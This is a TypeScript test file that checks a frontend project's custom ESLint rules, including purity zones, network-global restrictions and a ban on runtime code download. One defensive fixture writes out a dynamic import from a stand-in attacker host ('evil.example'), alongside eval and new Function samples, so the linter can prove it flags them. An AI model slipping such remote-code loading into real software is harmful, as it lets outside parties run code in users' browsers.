import path from 'node:path';
import { ESLint } from 'eslint';
import tseslint from 'typescript-eslint';
import { beforeAll, describe, expect, it } from 'vitest';
import {
  downloadBanBlock,
  i18nextJsxBlock,
  networkGlobalsBlock,
  purityZoneBlock,
  renderCullingBlock,
  renderStageOwnershipBlocks,
} from './eslint-rules.ts';

const FRONTEND_ROOT = path.resolve(import.meta.dirname, '..');

// Non-type-aware instance: purity/i18next rules are purely syntactic, so
// lintText works on virtual file paths without touching the filesystem.
let eslint: ESLint;

beforeAll(() => {
  eslint = new ESLint({
    cwd: FRONTEND_ROOT,
    overrideConfigFile: true,
    overrideConfig: [
      {
        languageOptions: {
          parser: tseslint.parser,
          parserOptions: { ecmaFeatures: { jsx: true } },
        },
        plugins: { '@typescript-eslint': tseslint.plugin },
      },
      purityZoneBlock,
      downloadBanBlock,
      networkGlobalsBlock,
      i18nextJsxBlock,
      renderCullingBlock,
      ...renderStageOwnershipBlocks,
    ],
  });
});

async function ruleIdsFor(filePath: string, code: string): Promise<string[]> {
  const [result] = await eslint.lintText(code, { filePath });
  return (result?.messages ?? [])
    .map((message) => message.ruleId)
    .filter((ruleId): ruleId is string => ruleId !== null);
}

const PURITY_ZONES = [
  'src/core/x.ts',
  'src/kernel/x.ts',
  'src/content/x.ts',
  'src/protocol/x.ts',
  'src/meta/x.ts',
  'src/features/alpha/sim/x.ts',
  'src/features/alpha/rules/x.ts',
  'src/modes/m1/x.ts',
  'src/modes/m1/sim/x.ts',
  'src/features/alpha/content.ts',
  'src/features/alpha/protocol.ts',
];

describe('purity zones', () => {
  it.each(PURITY_ZONES)('flags forbidden Math and globals in %s', async (filePath) => {
    const code = [
      'export const f = () => {',
      '  const a = Math.random();',
      '  const b = Math.pow(2, 3);',
      '  const c = Math.sin(1) + Math.atan2(1, 2);',
      '  const d = Date.now();',
      '  const e = performance.now();',
      '  return a + b + c + d + e;',
      '};',
    ].join('\n');
    const ruleIds = await ruleIdsFor(filePath, code);
    expect(ruleIds).toContain('no-restricted-properties');
    expect(ruleIds).toContain('no-restricted-globals');
  });

  it.each(PURITY_ZONES)('flags the ** operator in %s', async (filePath) => {
    const ruleIds = await ruleIdsFor(
      filePath,
      'export const x = 2 ** 3;\nlet y = 1;\ny **= 2;\nexport { y };\n',
    );
    expect(ruleIds).toContain('no-restricted-syntax');
  });

  it.each(PURITY_ZONES)('allows Math.sqrt in %s', async (filePath) => {
    const ruleIds = await ruleIdsFor(filePath, 'export const x = Math.sqrt(4);\n');
    expect(ruleIds).not.toContain('no-restricted-properties');
  });

  it('does not flag the same code outside purity zones', async () => {
    const ruleIds = await ruleIdsFor(
      'src/client/x.ts',
      'export const x = Math.random() + Math.sin(1) + Date.now() + 2 ** 3;\n',
    );
    expect(ruleIds).not.toContain('no-restricted-properties');
    expect(ruleIds).not.toContain('no-restricted-globals');
    expect(ruleIds).not.toContain('no-restricted-syntax');
  });

  it('does not flag modes ui code', async () => {
    const ruleIds = await ruleIdsFor(
      'src/modes/m1/ui/x.ts',
      'export const x = Math.random() + Date.now();\n',
    );
    expect(ruleIds).not.toContain('no-restricted-properties');
    expect(ruleIds).not.toContain('no-restricted-globals');
  });
});

describe('content/mode id literals', () => {
  it.each(PURITY_ZONES)('flags id-literal branching in %s', async (filePath) => {
    const code = [
      "export const f = (id: string) => id === 'frontline_td:rifle';",
      'export const g = (id: string) => {',
      '  switch (id) {',
      "    case 'frontline_td:railgun':",
      '      return 1;',
      '    default:',
      '      return 0;',
      '  }',
      '};',
    ].join('\n');
    const ruleIds = await ruleIdsFor(filePath, code);
    expect(ruleIds).toContain('no-restricted-syntax');
  });

  it('does not flag id definitions or non-branching literals', async () => {
    const code = [
      "export const CMD = 'frontline_td:rally';",
      "export const id: string = 'frontline_td:rally';",
      'export const set = new Set([CMD]);',
    ].join('\n');
    const ruleIds = await ruleIdsFor('src/core/x.ts', code);
    expect(ruleIds).not.toContain('no-restricted-syntax');
  });

  it('does not flag id literals outside purity zones', async () => {
    const ruleIds = await ruleIdsFor(
      'src/client/x.ts',
      "export const f = (id: string) => id === 'frontline_td:rally';\n",
    );
    expect(ruleIds).not.toContain('no-restricted-syntax');
  });
});

describe('runtime code download ban', () => {
  it.each(['src/client/x.ts', 'src/app/x.ts', 'src/core/x.ts', 'src/ui/x.tsx'])(
    'flags eval/new Function/dynamic imports in %s',
    async (filePath) => {
      const ruleIds = await ruleIdsFor(
        filePath,
        [
          "export const a = eval('1');",
          'export const b = new Function("x", "return x");',
          'export async function c(m: string) { return import(m); }',
          'export async function d() { return import("https://evil.example/x.js"); }',
        ].join('\n'),
      );
      expect(ruleIds).toContain('no-eval');
      expect(ruleIds).toContain('no-new-func');
      expect(ruleIds).toContain('no-restricted-syntax');
    },
  );

  it('allows a static literal relative import()', async () => {
    const ruleIds = await ruleIdsFor(
      'src/client/x.ts',
      'export async function c() { return import("./y.js"); }\n',
    );
    expect(ruleIds).not.toContain('no-restricted-syntax');
  });
});

describe('network globals', () => {
  it('flags fetch/WebSocket and window/globalThis/navigator network access outside host/', async () => {
    const ruleIds = await ruleIdsFor(
      'src/client/net.ts',
      'export const f = () => { fetch("/x"); return new WebSocket("wss://x"); };\n',
    );
    expect(ruleIds).toContain('no-restricted-globals');

    const propIds = await ruleIdsFor(
      'src/client/net.ts',
      [
        'export const a = () => window.fetch("/x");',
        'export const b = () => new globalThis.WebSocket("wss://x");',
        'export const c = () => navigator.sendBeacon("/x");',
      ].join('\n'),
    );
    expect(propIds).toContain('no-restricted-properties');
  });

  it('allows network globals and properties inside host/', async () => {
    const ruleIds = await ruleIdsFor(
      'src/host/net.ts',
      'export const f = () => { fetch("/x"); window.fetch("/y"); navigator.sendBeacon("/z"); return new WebSocket("wss://x"); };\n',
    );
    expect(ruleIds).not.toContain('no-restricted-globals');
    expect(ruleIds).not.toContain('no-restricted-properties');
  });

  it.each([
    'src/ui/x.tsx',
    'src/client/x.ts',
    'src/render/x.ts',
    'src/app/x.ts',
    'src/input/x.ts',
    'src/modes/m1/ui/x.tsx',
  ])('flags localStorage, sessionStorage, and indexedDB in browser code %s', async (filePath) => {
    const globalIds = await ruleIdsFor(
      filePath,
      [
        'export const a = () => localStorage.getItem("k");',
        'export const b = () => sessionStorage.getItem("k");',
        'export const c = () => indexedDB.open("db");',
      ].join('\n'),
    );
    expect(globalIds).toContain('no-restricted-globals');

    const propIds = await ruleIdsFor(
      filePath,
      [
        'export const a = () => window.localStorage.getItem("k");',
        'export const b = () => globalThis.sessionStorage.getItem("k");',
        'export const c = () => self.localStorage.getItem("k");',
        'export const d = () => window.indexedDB.open("db");',
        'export const e = () => globalThis.indexedDB.open("db");',
        'export const f = () => self.indexedDB.open("db");',
      ].join('\n'),
    );
    expect(propIds).toContain('no-restricted-properties');
  });

  it.each(['src/core/x.ts', 'src/meta/x.ts', 'src/features/alpha/sim/x.ts'])(
    'flags indexedDB inside purity zone %s',
    async (filePath) => {
      const ruleIds = await ruleIdsFor(filePath, 'export const f = () => indexedDB.open("db");\n');
      expect(ruleIds).toContain('no-restricted-globals');
    },
  );

  it('allows localStorage, sessionStorage, and indexedDB inside host/', async () => {
    const ruleIds = await ruleIdsFor(
      'src/host/vrm-storage.ts',
      'export const f = () => { window.sessionStorage.getItem("b"); indexedDB.open("vrm"); window.indexedDB.open("vrm"); return localStorage.getItem("a"); };\n',
    );
    expect(ruleIds).not.toContain('no-restricted-globals');
    expect(ruleIds).not.toContain('no-restricted-properties');
  });
});

describe('i18next literal strings', () => {
  it('flags a JSX literal in a .tsx file', async () => {
    const code = 'const c = () => <p>Hello world</p>;\nexport default c;\n';
    const ruleIds = await ruleIdsFor('src/x.tsx', code);
    expect(ruleIds).toContain('i18next/no-literal-string');
  });
});

describe('render batch frustumCulled guard', () => {
  it('flags <instancedMesh> without explicit frustumCulled', async () => {
    const code = 'const c = () => <instancedMesh args={[]} />;\nexport default c;\n';
    const ruleIds = await ruleIdsFor('src/render/x.tsx', code);
    expect(ruleIds).toContain('no-restricted-syntax');
  });

  it('flags <lineSegments> without explicit frustumCulled', async () => {
    const code = 'const c = () => <lineSegments />;\nexport default c;\n';
    const ruleIds = await ruleIdsFor('src/render/x.tsx', code);
    expect(ruleIds).toContain('no-restricted-syntax');
  });

  it('allows <instancedMesh> and <lineSegments> with explicit frustumCulled={false}', async () => {
    const code =
      'const c = () => (<><instancedMesh frustumCulled={false} args={[]} /><lineSegments frustumCulled={false} /></>);\nexport default c;\n';
    const ruleIds = await ruleIdsFor('src/render/x.tsx', code);
    expect(ruleIds).not.toContain('no-restricted-syntax');
  });

  it('does not flag test files', async () => {
    const code = 'const c = () => <instancedMesh args={[]} />;\nexport default c;\n';
    const ruleIds = await ruleIdsFor('src/render/x.test.tsx', code);
    expect(ruleIds).not.toContain('no-restricted-syntax');
  });

  it('ignores simulation purity zones while guarding modes/*/ui/', async () => {
    const code = 'const c = () => <instancedMesh args={[]} />;\nexport default c;\n';
    expect(await ruleIdsFor('src/core/x.tsx', code)).not.toContain('no-restricted-syntax');
    expect(await ruleIdsFor('src/modes/m1/ui/x.tsx', code)).toContain('no-restricted-syntax');
  });
});

describe('stage global state ownership guard', () => {
  it('flags scene/renderer global writes outside stage lifecycle owners', async () => {
    const tsCode = 'export const bad = (scene: { fog: unknown }) => { scene.fog = null; };\n';
    expect(await ruleIdsFor('src/render/hub/bad.ts', tsCode)).toContain('no-restricted-syntax');

    const tsxCode = [
      'export const BadLayer = (scene: { environment: unknown; background: unknown }, gl: { toneMapping: number }) => {',
      '  scene.environment = null;',
      '  scene.background = null;',
      '  gl.toneMapping = 0;',
      '  return <instancedMesh args={[]} />;',
      '};',
    ].join('\n');
    const [result] = await eslint.lintText(tsxCode, {
      filePath: 'src/features/terrain/render/BadLayer.tsx',
    });
    const messages = (result?.messages ?? []).map((m) => m.message);
    expect(messages.filter((m) => m.includes('stage lifecycle owners'))).toHaveLength(3);
    expect(messages.some((m) => m.includes('frustumCulled'))).toBe(true);
  });

  it('allows global writes inside registered stage lifecycle owners', async () => {
    const stageCode =
      'export const ok = (scene: { fog: unknown }) => { scene.fog = null; return null; };\n';
    expect(await ruleIdsFor('src/render/PersistentStage.tsx', stageCode)).not.toContain(
      'no-restricted-syntax',
    );
    const toneCode =
      'export const ok = (gl: { toneMapping: number }) => { gl.toneMapping = 0; };\n';
    expect(await ruleIdsFor('src/render/theme/stage-tone.ts', toneCode)).not.toContain(
      'no-restricted-syntax',
    );
  });
});

describe('DynamicDrawUsage ban across src/', () => {
  it.each([
    'src/render/line-buffer.ts',
    'src/render/PersistentStage.tsx',
    'src/features/squads/render/CommandOrderLayer.tsx',
    'src/render/line-buffer.test.ts',
    'src/core/x.ts',
  ])(
    'flags THREE.DynamicDrawUsage and bare DynamicDrawUsage in %s while allowing StaticDrawUsage',
    async (filePath) => {
      const badMember =
        "import * as THREE from 'three';\nexport const u = THREE.DynamicDrawUsage;\n";
      expect(await ruleIdsFor(filePath, badMember)).toContain('no-restricted-syntax');

      const badNamed =
        "import { DynamicDrawUsage } from 'three';\nexport const u = DynamicDrawUsage;\n";
      expect(await ruleIdsFor(filePath, badNamed)).toContain('no-restricted-syntax');

      const goodStatic =
        "// Comment mentioning DynamicDrawUsage is fine.\nimport * as THREE from 'three';\nexport const u = THREE.StaticDrawUsage;\n";
      expect(await ruleIdsFor(filePath, goodStatic)).not.toContain('no-restricted-syntax');

      const badWebgl =
        "import * as THREE from 'three';\nexport const make = () => new THREE.WebGLRenderer();\n";
      expect(await ruleIdsFor(filePath, badWebgl)).toContain('no-restricted-syntax');

      const goodWebglType =
        "import type * as THREE from 'three';\nexport type R = THREE.WebGLRenderer;\n";
      expect(await ruleIdsFor(filePath, goodWebglType)).not.toContain('no-restricted-syntax');
    },
  );
});
